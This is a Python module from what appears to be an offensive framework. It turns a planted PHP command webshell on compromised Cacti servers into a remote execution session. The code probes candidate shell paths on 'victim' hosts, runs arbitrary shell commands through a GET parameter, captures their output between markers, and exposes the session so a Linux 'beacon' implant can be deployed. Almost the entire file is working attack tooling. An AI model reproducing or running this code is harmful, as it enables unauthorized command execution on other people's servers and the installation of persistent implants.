"""Command webshell HTTP session adapter.

Turns any GET-param PHP command shell (the 4http2shell Cacti webshell,
``shell.php?c=cmd``-style endpoints) into a session-like exec channel
with the same ``alive()``/``run()`` interface the beacon delivery path
expects (:class:`modules.php2shell_rce.Php2ShellSession`,
:class:`modules.atomic_exploit_bridge._ShellSession`), so a web-shell
foothold can deploy the Linux beacon without any bind or reverse shell.

The adapter issues one HTTP GET per command with the marker pattern
``echo <start>; <command>; echo <end>:`` embedded through the command
parameter, then captures everything between the markers as the command
output. Candidate shell paths cover the 4http2shell default drop path
(``/srv/cacti-lpe/4http-shell.php`` served under the Cacti base URL)
and the webroot root; the ``url`` builtin (the operator-facing base URL
used by the ``cacti_http2shell`` addon) takes precedence when assigned.

Surfaces:
    - ``HttpCmdSession`` — injectable session for ``deploy_client``.
    - ``session_for_target`` — resolution over candidate URLs, ``None``
      when none of them executes a probe command.
"""

from __future__ import annotations

import secrets
from typing import Any

import requests

DEFAULT_TIMEOUT_S = 30
MARKER_START = "___LAZY_START___"
MARKER_END = "___LAZY_END___"
ALIVE_NONCE_PREFIX = "ok_"
_WEB_PORT_CANDIDATES = (80, 8080)
_PATH_CANDIDATES = ("/cacti/4http-shell.php", "/4http-shell.php")
_MAX_OUTPUT_CHARS = 8000


class HttpCmdSession:
    """Session adapter over a GET-param PHP command webshell.

    Attributes:
        url: Shell endpoint (scheme, host, port and path included).
        param: GET parameter the shell executes (default ``c``).
    """

    def __init__(self, url: str, param: str = "c") -> None:
        """Store the shell coordinates.

        Args:
            url: Full shell endpoint URL.
            param: GET parameter name that carries the command.
        """
        self.url = str(url or "").rstrip("/")
        self.param = str(param or "c") or "c"

    def alive(self, timeout: int = 15) -> bool:
        """Return True when the webshell executes a probe command.

        Args:
            timeout: Wall-clock limit for the probe.

        Returns:
            True when the nonce echoed back through the response. An
            ``[error]`` line is never alive: transport failures embed
            the requested URL (probe nonce included) in their text, so
            a substring check alone would resurrect a dead shell.
        """
        nonce = f"{ALIVE_NONCE_PREFIX}{secrets.token_hex(4)}"
        output = self.run(f"echo {nonce}", timeout=timeout)
        text = output or ""
        if text.startswith("[error]"):
            return False
        return nonce in text

    def run(self, command: str, timeout: int = DEFAULT_TIMEOUT_S) -> str:
        """Execute one command through the webshell (never raises).

        Args:
            command: Shell command for the victim to run.
            timeout: Wall-clock limit for the HTTP call.

        Returns:
            Captured output between the markers, or an ``[error]`` line.
        """
        marker = secrets.token_hex(8)
        start = f"__LZ_{marker}_S__"
        end = f"__LZ_{marker}_E__"
        payload = f"echo {start}; {command}; echo {end}"
        try:
            response = requests.get(  # nosec B113 - timeout is a bounded dynamic expression
                self.url,
                params={self.param: payload},
                timeout=max(5, int(timeout)),
            )
        except Exception as exc:
            return f"[error] {exc}"[:200]
        body = response.text or ""
        if start not in body:
            return ""
        chunk = body.split(start, 1)[1]
        chunk = chunk.split(end, 1)[0]
        return chunk[:_MAX_OUTPUT_CHARS].strip()


def _candidate_urls(target: str, payload: dict[str, Any] | None) -> list[str]:
    """Build the shell URL candidates for one target.

    The ``url`` builtin (assigned for the ``cacti_http2shell`` addon)
    leads when present; the default ports and paths follow.

    Args:
        target: Victim address.
        payload: Payload mapping (may carry ``url``).

    Returns:
        Ordered candidate endpoint URLs.
    """
    urls: list[str] = []
    base = str((payload or {}).get("url", "") or "").strip()
    if base:
        urls.extend(f"{base.rstrip('/')}{path}" for path in _PATH_CANDIDATES)
    for port in _WEB_PORT_CANDIDATES:
        for path in _PATH_CANDIDATES:
            urls.append(f"http://{target}:{port}{path}")
    urls.append(f"http://{target}{_PATH_CANDIDATES[0]}")
    seen: set[str] = set()
    ordered: list[str] = []
    for url in urls:
        if url not in seen:
            seen.add(url)
            ordered.append(url)
    return ordered


def session_for_target(
    target: str,
    payload: dict[str, Any] | None = None,
    param: str = "c",
) -> HttpCmdSession | None:
    """Return a live command-webshell session for one host, or None.

    Probes the candidate shell URLs with a nonce echo; the first one
    that executes wins. Never raises.

    Args:
        target: Victim address.
        payload: Optional payload mapping override (tests).
        param: GET parameter name that carries the command.

    Returns:
        A live :class:`HttpCmdSession`, or None when nothing answers.
    """
    if payload is None:
        try:
            from core.config import load_payload

            payload = load_payload() or {}
        except Exception:
            payload = {}
    for url in _candidate_urls(str(target or "").strip(), payload):
        session = HttpCmdSession(url, param=param)
        if session.alive(timeout=15):
            return session
    return None


__all__ = ["HttpCmdSession", "session_for_target"]
